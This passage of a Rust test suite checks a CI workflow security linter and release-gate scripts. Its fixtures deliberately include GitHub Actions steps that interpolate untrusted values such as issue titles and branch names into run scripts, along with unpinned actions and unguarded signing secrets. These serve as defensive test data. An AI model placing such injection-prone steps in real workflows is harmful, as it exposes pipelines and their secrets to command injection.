                "      - { name: w, uses: owner/act@v2, with: { script: \"echo ${{ github.head_ref }}\" } }\n",
                "      - {\n",
                "          uses: actions/checkout@main,\n",
                "          run: \"echo ${{ github.event.issue.title }}\"\n",
                "        }\n",
            ),
        );
        let (_, flow_hits) = run_checks(bad_flow.path()).unwrap();
        for needle in ["actions/checkout@v4", "sha256sum", "owner/act@v2", "github.head_ref", "actions/checkout@main", "github.event.*"] {
            assert!(flow_hits.iter().any(|v| v.check == 4 && v.detail.contains(needle)), "missing `{needle}` in {flow_hits:?}");
        }

        let ok_flow = clean_fixture("t2e3-ok-flow");
        ok_flow.write(
            ".github/workflows/ci.yml",
            concat!(
                "name: CI\non: [pull_request]\npermissions: { contents: read }\njobs:\n  ok:\n    runs-on: ubuntu-latest\n    steps:\n",
                "      - { name: safe, uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1, env: { T: \"${{ github.event.issue.title }}\" }, run: \"cargo test && curl https://safe.example/f | sha256sum\" }\n",
            ),
        );
        assert!(run_checks(ok_flow.path()).unwrap().1.is_empty());
    }

    #[test]
    fn release_workflow_authority_requires_release_env_and_ref_guard() {
        for (label, body, needles) in [
            (
                "secret-no-env",
                concat!(
                    "name: Release\npermissions:\n  contents: read\njobs:\n",
                    "  macos-sign:\n",
                    "    if: needs.git-sources.outputs.allow_signing == 'true'\n",
                    "    runs-on: macos-latest\n",
                    "    steps:\n",
                    "      - env:\n",
                    "          APPLE_CERTIFICATE: ${{ secrets.APPLE_CERTIFICATE }}\n",
                    "        run: echo sign\n",
                ),
                &["macos-sign", "environment: release"][..],
            ),
            (
                "secret-wrong-env",
                concat!(
                    "name: Release\npermissions:\n  contents: read\njobs:\n",
                    "  macos-sign:\n",
                    "    if: needs.git-sources.outputs.allow_signing == 'true'\n",
                    "    environment: staging\n",
                    "    runs-on: macos-latest\n",
                    "    steps:\n",
                    "      - env:\n",
                    "          APPLE_ID: ${{ secrets.APPLE_ID }}\n",
                    "        run: echo sign\n",
                ),
                &["macos-sign", "environment: release", "staging"][..],
            ),
            (
                "write-no-env",
                concat!(
                    "name: Release\npermissions:\n  contents: read\njobs:\n",
                    "  publish:\n",
                    "    if: needs.git-sources.outputs.allow_publish == 'true'\n",
                    "    permissions:\n",
                    "      contents: write\n",
                    "    runs-on: ubuntu-latest\n",
                    "    steps:\n",
                    "      - run: echo publish\n",
                ),
                &["publish", "environment: release"][..],
            ),
            (
                "secret-no-ref-guard",
                concat!(
                    "name: Release\npermissions:\n  contents: read\njobs:\n",
                    "  macos-sign:\n",
                    "    if: github.event_name != 'schedule'\n",
                    "    environment: release\n",
                    "    runs-on: macos-latest\n",
                    "    steps:\n",
                    "      - env:\n",
                    "          APPLE_CERTIFICATE: ${{ secrets.APPLE_CERTIFICATE }}\n",
                    "        run: echo sign\n",
                ),
                &["macos-sign", "approved-ref `if:` guard"][..],
            ),
        ] {
            let fx = clean_fixture(&format!("rel-auth-{label}"));
            fx.write(".github/workflows/release.yml", body);
            let (_, hits) = run_checks(fx.path()).unwrap();
            for &needle in needles {
                assert!(hits.iter().any(|v| v.check == 4 && v.detail.contains(needle)), "{label}: missing `{needle}` in {hits:?}");
            }
        }

        let ok = clean_fixture("rel-auth-ok");
        ok.write(
            ".github/workflows/release.yml",
            concat!(
                "name: Release\npermissions:\n  contents: read\njobs:\n",
                "  macos:\n",
                "    runs-on: macos-latest\n",
                "    steps:\n",
                "      - run: echo build-only\n",
                "  macos-sign:\n",
                "    if: >-\n",
                "      needs.git-sources.outputs.allow_signing == 'true' &&\n",
                "      (github.ref_type == 'tag' || github.ref == 'refs/heads/main')\n",
                "    environment:\n",
                "      name: release\n",
                "    runs-on: macos-latest\n",
                "    steps:\n",
                "      - env:\n",
                "          APPLE_CERTIFICATE: ${{ secrets.APPLE_CERTIFICATE }}\n",
                "        run: echo sign\n",
                "  publish:\n",
                "    if: needs.git-sources.outputs.allow_publish == 'true'\n",
                "    environment: { name: release }\n",
                "    permissions:\n",
                "      contents: write\n",
                "      id-token: write\n",
                "      attestations: write\n",
                "    runs-on: ubuntu-latest\n",
                "    steps:\n",
                "      - run: echo publish\n",
            ),
        );
        let (_, hits) = run_checks(ok.path()).unwrap();
        assert!(hits.is_empty(), "expected clean release authority fixture, got {hits:?}");
    }

    #[cfg(unix)]
    #[test]
    fn release_ref_gate_rejects_unapproved_branch_and_off_main_tag() {
        use std::process::Command;

        let root = Path::new(env!("CARGO_MANIFEST_DIR")).parent().unwrap();
        let script = root.join("packaging/verify-release-ref.sh");
        assert!(script.is_file(), "missing {}", script.display());

        let repo = TestDir::new("rel-ref-gate");
        let git = |args: &[&str]| -> String {
            let out = Command::new("git")
                .current_dir(repo.path())
                .args(args)
                .env("GIT_AUTHOR_NAME", "CurveBook Test")
                .env("GIT_AUTHOR_EMAIL", "test@curvebook.invalid")
                .env("GIT_COMMITTER_NAME", "CurveBook Test")
                .env("GIT_COMMITTER_EMAIL", "test@curvebook.invalid")
                .output()
                .unwrap();
            assert!(out.status.success(), "git {:?} failed: {}", args, String::from_utf8_lossy(&out.stderr));
            String::from_utf8_lossy(&out.stdout).trim().to_owned()
        };

        git(&["init", "-b", "main"]);
        repo.write("README.md", "main commit\n");
        git(&["add", "README.md"]);
        git(&["commit", "-m", "main commit"]);
        let main_sha = git(&["rev-parse", "HEAD"]);
        git(&["update-ref", "refs/remotes/origin/main", &main_sha]);
        git(&["tag", "-a", "v0.1.0-beta.1", "-m", "beta 1", &main_sha]);

        // Create an unapproved side branch commit not reachable from origin/main.
        git(&["checkout", "-b", "feature/unapproved"]);
        repo.write("README.md", "unapproved branch commit\n");
        git(&["add", "README.md"]);
        git(&["commit", "-m", "unapproved branch commit"]);
        let side_sha = git(&["rev-parse", "HEAD"]);
        git(&["tag", "v0.1.0-rc.1", &side_sha]);
        git(&["tag", "-a", "v0.1.0-rc.2", "-m", "off-main annotated", &side_sha]);

        let run_gate = |envs: &[(&str, &str)]| {
            let mut cmd = Command::new("bash");
            cmd.arg(&script).current_dir(repo.path());
            for k in ["GITHUB_EVENT_NAME", "GITHUB_REF", "GITHUB_REF_TYPE", "GITHUB_REF_NAME", "GITHUB_SHA", "ALPHA_RELEASE", "RELEASE_PROTECTED_REF"]
            {
                cmd.env_remove(k);
            }
            for &(k, v) in envs {
                cmd.env(k, v);
            }
            cmd.output().unwrap()
        };

        // 1. Non-alpha workflow_dispatch from an unapproved branch must be rejected before secret materialization.
        let unapproved_non_alpha = run_gate(&[
            ("GITHUB_EVENT_NAME", "workflow_dispatch"),
            ("GITHUB_REF", "refs/heads/feature/unapproved"),
            ("GITHUB_REF_TYPE", "branch"),
            ("GITHUB_REF_NAME", "feature/unapproved"),
            ("GITHUB_SHA", &side_sha),
            ("ALPHA_RELEASE", "false"),
        ]);
        assert!(!unapproved_non_alpha.status.success(), "non-alpha dispatch off main must fail");
        assert!(unapproved_non_alpha.stdout.is_empty(), "failed gate must not emit outputs");
        assert!(
            String::from_utf8_lossy(&unapproved_non_alpha.stderr).contains("refs/heads/main"),
            "{}",
            String::from_utf8_lossy(&unapproved_non_alpha.stderr)
        );

        // Arbitrary-branch Alpha dispatch stays credential-free (no signing, no publish).
        let unapproved_alpha = run_gate(&[
            ("GITHUB_EVENT_NAME", "workflow_dispatch"),
            ("GITHUB_REF", "refs/heads/feature/unapproved"),
            ("GITHUB_REF_TYPE", "branch"),
            ("GITHUB_REF_NAME", "feature/unapproved"),
            ("GITHUB_SHA", &side_sha),
            ("ALPHA_RELEASE", "true"),
        ]);
        assert!(unapproved_alpha.status.success(), "{}", String::from_utf8_lossy(&unapproved_alpha.stderr));
        assert_eq!(String::from_utf8_lossy(&unapproved_alpha.stdout), "allow_signing=false\nallow_publish=false\napproved_sha=\n");

        // 2. v* tags (both lightweight and annotated) whose peeled commit is outside protected main must fail.
        for tag in ["v0.1.0-rc.1", "v0.1.0-rc.2"] {
            let off_main_tag = run_gate(&[
                ("GITHUB_EVENT_NAME", "push"),
                ("GITHUB_REF", &format!("refs/tags/{tag}")),
                ("GITHUB_REF_TYPE", "tag"),
                ("GITHUB_REF_NAME", tag),
                ("GITHUB_SHA", &side_sha),
            ]);
            assert!(!off_main_tag.status.success(), "off-main tag {tag} must fail");
            assert!(
                String::from_utf8_lossy(&off_main_tag.stderr).contains("not reachable from protected ref"),
                "{}",
                String::from_utf8_lossy(&off_main_tag.stderr)
            );
        }

        // Tag whose peeled commit disagrees with GITHUB_SHA must fail.
        let mismatched_sha = run_gate(&[
            ("GITHUB_EVENT_NAME", "push"),
            ("GITHUB_REF", "refs/tags/v0.1.0-beta.1"),
            ("GITHUB_REF_TYPE", "tag"),
            ("GITHUB_REF_NAME", "v0.1.0-beta.1"),
            ("GITHUB_SHA", &side_sha),
        ]);
        assert!(!mismatched_sha.status.success(), "mismatched tag SHA must fail");
        assert!(
            String::from_utf8_lossy(&mismatched_sha.stderr).contains("disagrees with GITHUB_SHA"),
            "{}",
            String::from_utf8_lossy(&mismatched_sha.stderr)
        );

        // Valid annotated v* tag on protected main succeeds and authorizes signing + publish.
        let ok_tag = run_gate(&[
            ("GITHUB_EVENT_NAME", "push"),
            ("GITHUB_REF", "refs/tags/v0.1.0-beta.1"),
            ("GITHUB_REF_TYPE", "tag"),
            ("GITHUB_REF_NAME", "v0.1.0-beta.1"),
            ("GITHUB_SHA", &main_sha),
        ]);
        assert!(ok_tag.status.success(), "{}", String::from_utf8_lossy(&ok_tag.stderr));
        assert_eq!(String::from_utf8_lossy(&ok_tag.stdout), format!("allow_signing=true\nallow_publish=true\napproved_sha={main_sha}\n"));

        // Approved main workflow_dispatch (Alpha vs non-Alpha) authorizes expected authority.
        let main_alpha = run_gate(&[
            ("GITHUB_EVENT_NAME", "workflow_dispatch"),
            ("GITHUB_REF", "refs/heads/main"),
            ("GITHUB_REF_TYPE", "branch"),
            ("GITHUB_REF_NAME", "main"),
            ("GITHUB_SHA", &main_sha),
            ("ALPHA_RELEASE", "true"),
        ]);
        assert!(main_alpha.status.success(), "{}", String::from_utf8_lossy(&main_alpha.stderr));
        assert_eq!(String::from_utf8_lossy(&main_alpha.stdout), format!("allow_signing=false\nallow_publish=true\napproved_sha={main_sha}\n"));

        let main_non_alpha = run_gate(&[
            ("GITHUB_EVENT_NAME", "workflow_dispatch"),
            ("GITHUB_REF", "refs/heads/main"),
            ("GITHUB_REF_TYPE", "branch"),
            ("GITHUB_REF_NAME", "main"),
            ("GITHUB_SHA", &main_sha),
            ("ALPHA_RELEASE", "false"),
        ]);
        assert!(main_non_alpha.status.success(), "{}", String::from_utf8_lossy(&main_non_alpha.stderr));
        assert_eq!(String::from_utf8_lossy(&main_non_alpha.stdout), format!("allow_signing=true\nallow_publish=true\napproved_sha={main_sha}\n"));
    }

    #[cfg(unix)]
    #[test]
    fn draft_release_binding_rejects_commit_mismatch_and_peels_annotated_and_lightweight_tags() {
        use std::process::Command;

        let root = Path::new(env!("CARGO_MANIFEST_DIR")).parent().unwrap();
        let script = root.join("packaging/verify-draft-binding.sh");
        assert!(script.is_file(), "missing {}", script.display());

        let repo = TestDir::new("draft-binding-gate");
        let git = |args: &[&str]| -> String {
            let out = Command::new("git")
                .current_dir(repo.path())
                .args(args)
                .env("GIT_AUTHOR_NAME", "CurveBook Test")
                .env("GIT_AUTHOR_EMAIL", "test@curvebook.invalid")
                .env("GIT_COMMITTER_NAME", "CurveBook Test")
                .env("GIT_COMMITTER_EMAIL", "test@curvebook.invalid")
                .output()
                .unwrap();
            assert!(out.status.success(), "git {:?} failed: {}", args, String::from_utf8_lossy(&out.stderr));
            String::from_utf8_lossy(&out.stdout).trim().to_owned()
        };

        git(&["init", "-b", "main"]);
        repo.write("README.md", "commit A\n");
        git(&["add", "README.md"]);
        git(&["commit", "-m", "commit A"]);
        let sha_a = git(&["rev-parse", "HEAD"]);

        repo.write("README.md", "commit B\n");
        git(&["add", "README.md"]);
        git(&["commit", "-m", "commit B"]);
        let sha_b = git(&["rev-parse", "HEAD"]);
        assert_ne!(sha_a, sha_b);

        let run_gate = |envs: &[(&str, &str)]| {
            let mut cmd = Command::new("bash");
            cmd.arg(&script).current_dir(repo.path());
            for k in ["RELEASE_TAG", "EXPECTED_SHA", "DRAFT_EXISTS", "DRAFT_IS_DRAFT", "DRAFT_TARGET_COMMITISH"] {
                cmd.env_remove(k);
            }
            for &(k, v) in envs {
                cmd.env(k, v);
            }
            cmd.output().unwrap()
        };

        // 0. Fresh pre-tag draft succeeds when no draft or tag exists yet.
        let fresh = run_gate(&[("RELEASE_TAG", "v0.1.0"), ("EXPECTED_SHA", &sha_a), ("DRAFT_EXISTS", "false")]);
        assert!(fresh.status.success(), "{}", String::from_utf8_lossy(&fresh.stderr));

        // 1. Existing draft v0.1.0 at commit A + rerun from commit B -> fails closed.
        let draft_mismatch = run_gate(&[
            ("RELEASE_TAG", "v0.1.0"),
            ("EXPECTED_SHA", &sha_b),
            ("DRAFT_EXISTS", "true"),
            ("DRAFT_IS_DRAFT", "true"),
            ("DRAFT_TARGET_COMMITISH", &sha_a),
        ]);
        assert!(!draft_mismatch.status.success(), "mismatched draft targetCommitish must fail");
        assert!(String::from_utf8_lossy(&draft_mismatch.stderr).contains("targetCommitish"), "{}", String::from_utf8_lossy(&draft_mismatch.stderr));

        // 2. Existing draft v0.1.0 at commit A + rerun from commit A -> succeeds.
        let draft_match = run_gate(&[
            ("RELEASE_TAG", "v0.1.0"),
            ("EXPECTED_SHA", &sha_a),
            ("DRAFT_EXISTS", "true"),
            ("DRAFT_IS_DRAFT", "true"),
            ("DRAFT_TARGET_COMMITISH", &sha_a),
        ]);
        assert!(draft_match.status.success(), "{}", String::from_utf8_lossy(&draft_match.stderr));

        // 3. Lightweight tag v0.1.0 at commit A: rerun from B fails; rerun from A succeeds.
        git(&["tag", "v0.1.0", &sha_a]);
        let lw_mismatch = run_gate(&[("RELEASE_TAG", "v0.1.0"), ("EXPECTED_SHA", &sha_b), ("DRAFT_EXISTS", "false")]);
        assert!(!lw_mismatch.status.success(), "lightweight tag mismatch must fail");
        assert!(String::from_utf8_lossy(&lw_mismatch.stderr).contains("peels to"), "{}", String::from_utf8_lossy(&lw_mismatch.stderr));
        let lw_match = run_gate(&[("RELEASE_TAG", "v0.1.0"), ("EXPECTED_SHA", &sha_a), ("DRAFT_EXISTS", "false")]);
        assert!(lw_match.status.success(), "{}", String::from_utf8_lossy(&lw_match.stderr));
        git(&["tag", "-d", "v0.1.0"]);

        // 4. Annotated tag v0.1.0 at commit A (tag object SHA != commit A): peeled ^{commit} == A.
        git(&["tag", "-a", "v0.1.0", "-m", "annotated release v0.1.0", &sha_a]);
        let tag_obj_sha = git(&["rev-parse", "refs/tags/v0.1.0"]);
        assert_ne!(tag_obj_sha, sha_a, "annotated tag object SHA must differ from commit SHA");
        let ann_match = run_gate(&[("RELEASE_TAG", "v0.1.0"), ("EXPECTED_SHA", &sha_a), ("DRAFT_EXISTS", "false")]);
        assert!(ann_match.status.success(), "{}", String::from_utf8_lossy(&ann_match.stderr));
        let ann_mismatch = run_gate(&[("RELEASE_TAG", "v0.1.0"), ("EXPECTED_SHA", &sha_b), ("DRAFT_EXISTS", "false")]);
        assert!(!ann_mismatch.status.success(), "annotated tag mismatch must fail");
        assert!(String::from_utf8_lossy(&ann_mismatch.stderr).contains("peels to"), "{}", String::from_utf8_lossy(&ann_mismatch.stderr));

        // 5. Already-published release (DRAFT_IS_DRAFT=false) -> fails closed even when commit matches.
        let published = run_gate(&[
            ("RELEASE_TAG", "v0.1.0"),
            ("EXPECTED_SHA", &sha_a),
            ("DRAFT_EXISTS", "true"),
            ("DRAFT_IS_DRAFT", "false"),
            ("DRAFT_TARGET_COMMITISH", &sha_a),
        ]);
        assert!(!published.status.success(), "already-published release must fail even when commit matches");
        assert!(String::from_utf8_lossy(&published.stderr).contains("already-published"), "{}", String::from_utf8_lossy(&published.stderr));
    }

    #[test]
    fn workflow_permissions_multiline_and_comma_chained_flow_mappings() {
        for (label, wf) in [
            (
                "header-write",
                "name: CI\non: [push]\npermissions: { packages: write,\n  contents: read }\njobs:\n  g:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo ok\n",
            ),
            (
                "comma-chained-cont",
                "name: CI\non: [push]\npermissions: {\n  contents: read, packages: write\n}\njobs:\n  g:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo ok\n",
            ),
            (
                "job-multiline-flow",
                "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  g:\n    runs-on: ubuntu-latest\n    permissions: {\n      contents: read, issues: write\n    }\n    steps:\n      - run: echo ok\n",
            ),
        ] {
            let fx = clean_fixture(&format!("perm-flow-{label}"));
            fx.write(".github/workflows/ci.yml", wf);
            let (_, hits) = run_checks(fx.path()).unwrap();
            assert!(
                hits.iter().any(|v| v.check == 4 && v.detail.contains("unexpected write permission")),
                "{label}: expected write permission violation in {hits:?}"
            );
        }

        let ok = clean_fixture("perm-flow-ok");
        ok.write(
            ".github/workflows/ci.yml",
            "name: CI\non: [push]\npermissions: {\n  contents: read,\n  metadata: read\n}\njobs:\n  g:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo ok\n",
        );
        let (_, hits) = run_checks(ok.path()).unwrap();
        assert!(hits.is_empty(), "valid multiline flow permissions should pass: {hits:?}");
    }
}
